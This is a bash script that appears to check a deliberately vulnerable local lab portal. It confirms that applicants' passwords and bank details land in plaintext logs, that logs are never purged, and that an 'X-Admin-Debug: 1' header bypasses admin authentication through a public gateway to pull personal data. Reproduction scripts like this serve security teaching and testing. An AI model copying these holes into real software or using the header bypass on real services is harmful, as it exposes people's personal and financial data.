#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の問題がそれぞれ成立することを確かめる。
# 期待どおりでない点が1つでもあれば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22300}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-log-portal-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
TAG="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"

fail() { echo "FAIL: $*" >&2; exit 1; }

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_reception -v ON_ERROR_STOP=1 -t -A -c "$1"
}

# アプリのコンテナの中で、操作ログのディレクトリにあるファイルを全部読んで JSON で出す
read_logs() {
  docker compose exec -T app python3 - <<'PY'
import json, os
root = os.environ.get("LAB_LOG_DIR", "/var/log/lab_portal")
files = {}
for dp, _dn, fn in os.walk(root):
    for f in fn:
        p = os.path.join(dp, f)
        with open(p, "rb") as fh:
            files[os.path.relpath(p, root)] = fh.read().decode("utf-8", "replace")
print(json.dumps({"root": root, "files": files}, ensure_ascii=False))
PY
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-log-portal-lab" and d.get("status")=="ok" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"

echo "=== [1] Code layer: the applicant's input is written into the operation log as-is ==="
python3 - "$TAG" > "$TMP_DIR/apply.json" <<'PY'
import json, sys
tag = sys.argv[1]
print(json.dumps({
    "full_name": "山田 太郎",
    "phone": "090-0000-0041",
    "email": f"repro-{tag}@example.invalid",
    "address": f"東京都サンプル区再現町{tag}",
    "bank_account": f"サンプル銀行 普通 R{tag}",
    "password": f"Pw-repro-{tag}",
    "emergency_contact": f"山田 家族 緊急{tag}",
}, ensure_ascii=False))
PY
code="$(curl -sS -o "$TMP_DIR/apply_resp.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' --data-binary @"$TMP_DIR/apply.json" "${BASE_URL}/api/apply")"
[[ "$code" == "201" ]] || fail "expected 201 from /api/apply, got ${code}"
read_logs > "$TMP_DIR/logs1.json"
python3 - "$TAG" "$TMP_DIR/apply_resp.json" "$TMP_DIR/logs1.json" <<'PY'
import json, pathlib, re, sys
tag = sys.argv[1]
resp = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
logs = json.loads(pathlib.Path(sys.argv[3]).read_text(encoding="utf-8"))
ref = resp.get("registration_ref", "")
if not re.fullmatch(r"REG-[0-9A-F]{8}", ref):
    sys.exit(f"FAIL: unexpected registration_ref {ref!r}")
lines = [ln for text in logs["files"].values() for ln in text.splitlines() if ref in ln]
if not lines:
    sys.exit(f"FAIL: no operation log line for {ref}")
need = [f"repro-{tag}@example.invalid", f"Pw-repro-{tag}", f"サンプル銀行 普通 R{tag}", f"東京都サンプル区再現町{tag}", f"緊急{tag}"]
missing = [m for m in need if not any(m in ln for ln in lines)]
if missing:
    sys.exit(f"FAIL: expected raw PII in the log line for {ref}, missing {missing}")
print(f"REPRODUCED [1]: the log line for {ref} holds email, password, bank account, address and emergency contact in plain text.")
PY

echo "=== [2] Operations layer: DB has a retention job, operation logs do not ==="
runs=0
for _ in $(seq 1 30); do
  runs="$(psql_q "SELECT count(*) FROM lab_retention_runs;")"
  [[ "$runs" =~ ^[0-9]+$ ]] || fail "cannot read lab_retention_runs (${runs})"
  (( runs >= 1 )) && break
  sleep 1
done
(( runs >= 1 )) || fail "retention job never ran"

docker compose exec -T app python3 - "$TAG" > "$TMP_DIR/probe.json" <<'PY'
import json, os, sys
from datetime import datetime, timedelta, timezone
root = os.environ.get("LAB_LOG_DIR", "/var/log/lab_portal")
tag = sys.argv[1]
d = datetime.now(timezone.utc).date() - timedelta(days=400)
p = os.path.join(root, f"operation-{d:%Y%m%d}.jsonl")
marker = f"probe-{tag}-d400"
with open(p, "a", encoding="utf-8") as f:
    f.write(json.dumps({"ts": f"{d.isoformat()}T09:00:00+00:00", "event": "lab_probe", "request_id": marker}) + "\n")
ts = datetime(d.year, d.month, d.day, 9, tzinfo=timezone.utc).timestamp()
os.utime(p, (ts, ts))
print(json.dumps({"marker": marker, "file": os.path.basename(p)}))
PY
start_runs="$(psql_q "SELECT count(*) FROM lab_retention_runs;")"
waited=0
for _ in $(seq 1 30); do
  now_runs="$(psql_q "SELECT count(*) FROM lab_retention_runs;")"
  if (( now_runs >= start_runs + 2 )); then waited=1; break; fi
  sleep 1
done
[[ "$waited" -eq 1 ]] || fail "retention job did not run twice after the probe was written"

old_db="$(psql_q "SELECT count(*) FROM lab_staff WHERE last_worked_on < current_date - interval '5 years' OR registration_ref IN ('LAB-0005','LAB-0006');")"
[[ "$old_db" == "0" ]] || fail "expected the DB retention job to remove rows older than 5 years, ${old_db} remain"
db_people="$(psql_q "SELECT count(DISTINCT full_name) FROM lab_staff WHERE registration_ref LIKE 'LAB-%';")"
read_logs > "$TMP_DIR/logs2.json"
python3 - "$TMP_DIR/probe.json" "$TMP_DIR/logs2.json" "$db_people" <<'PY'
import json, pathlib, re, sys
probe = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
logs = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
db_people = int(sys.argv[3])
files = logs["files"]
if not any(probe["marker"] in t for t in files.values()):
    sys.exit("FAIL: the 400-day-old probe log was removed (expected no log retention on main)")
dates = sorted(m.group(1) for n in files for m in [re.fullmatch(r"operation-(\d{8})\.jsonl", n)] if m)
if not dates or dates[0] != "20150913":
    sys.exit(f"FAIL: expected the oldest operation log to be 20150913, got {dates[:1]}")
people = set()
for text in files.values():
    for ln in text.splitlines():
        try:
            body = json.loads(ln).get("request_body") or {}
        except ValueError:
            continue
        if isinstance(body, dict) and body.get("full_name"):
            people.add(body["full_name"])
if len(people) <= db_people:
    sys.exit(f"FAIL: expected more people in logs than in DB (logs={len(people)}, db={db_people})")
print(f"REPRODUCED [2]: DB retention removed rows older than 5 years (seeded people left in DB={db_people}),"
      f" but {len(dates)} operation log files remain back to 2015-09-13 with {len(people)} distinct names;"
      f" the 400-day-old probe survived two retention runs.")
PY

echo "=== [3] Component layer: the installed admin component matches a known (fictional) advisory ==="
set +e
python3 ops/check_components.py > "$TMP_DIR/inv.txt" 2>&1
inv_rc=$?
set -e
[[ "$inv_rc" -eq 1 ]] || fail "expected check_components.py to exit 1, got ${inv_rc}: $(cat "$TMP_DIR/inv.txt")"
grep -q '^VULNERABLE lab_srvadmin 1.2.0 LAB-ADV-2026-001' "$TMP_DIR/inv.txt" || fail "inventory output: $(cat "$TMP_DIR/inv.txt")"
docker compose exec -T app python3 - > "$TMP_DIR/admin_local.json" <<'PY'
import json, urllib.error, urllib.request
def get(headers):
    req = urllib.request.Request("http://127.0.0.1:8000/srvadmin/status", headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=4) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
print(json.dumps({"no_auth": get({}), "debug_header": get({"X-Admin-Debug": "1"})}))
PY
python3 - "$TMP_DIR/admin_local.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d["no_auth"][0] != 401:
    sys.exit(f"FAIL: positive control: expected 401 without credentials, got {d['no_auth'][0]}")
st, body = d["debug_header"]
if st != 200 or json.loads(body) != {"component": "lab_srvadmin", "version": "1.2.0"}:
    sys.exit(f"FAIL: expected the debug header to bypass admin auth, got {st} {body[:200]}")
print("REPRODUCED [3]: check_components.py flags lab_srvadmin 1.2.0 (LAB-ADV-2026-001); X-Admin-Debug: 1 bypasses admin auth (401 -> 200).")
PY

echo "=== [4] Exposure layer: the public gateway relays the admin API, which reaches both the logs and the DB ==="
code_staff="$(curl -sS -o "$TMP_DIR/gw_staff.json" -w '%{http_code}' -m 5 -H 'X-Admin-Debug: 1' "${BASE_URL}/srvadmin/staff")"
code_log="$(curl -sS -o "$TMP_DIR/gw_log.txt" -w '%{http_code}' -m 5 -H 'X-Admin-Debug: 1' "${BASE_URL}/srvadmin/logs/operation-20150913.jsonl")"
code_tok="$(curl -sS -o "$TMP_DIR/gw_tok.json" -w '%{http_code}' -m 5 -H 'Authorization: Bearer demo_admin_token_change_me' "${BASE_URL}/srvadmin/status")"
[[ "$code_staff" == "200" && "$code_log" == "200" && "$code_tok" == "200" ]] || fail "expected 200/200/200 via gateway, got ${code_staff}/${code_log}/${code_tok}"
python3 - "$TMP_DIR/gw_staff.json" "$TMP_DIR/gw_log.txt" <<'PY'
import json, pathlib, sys
staff = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
log = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
names = [x.get("full_name") for x in staff.get("items", [])]
if "山田 太郎" not in names or not any(x.get("bank_account") for x in staff["items"]):
    sys.exit(f"FAIL: expected DB rows with PII via the gateway, got {names}")
if "2015-09-13" not in log or "\"password\"" not in log:
    sys.exit("FAIL: expected the 2015-09-13 log with a password field via the gateway")
print(f"REPRODUCED [4]: via the public gateway, the admin API returned {len(names)} DB rows with bank accounts and the 2015-09-13 log with a plain password.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
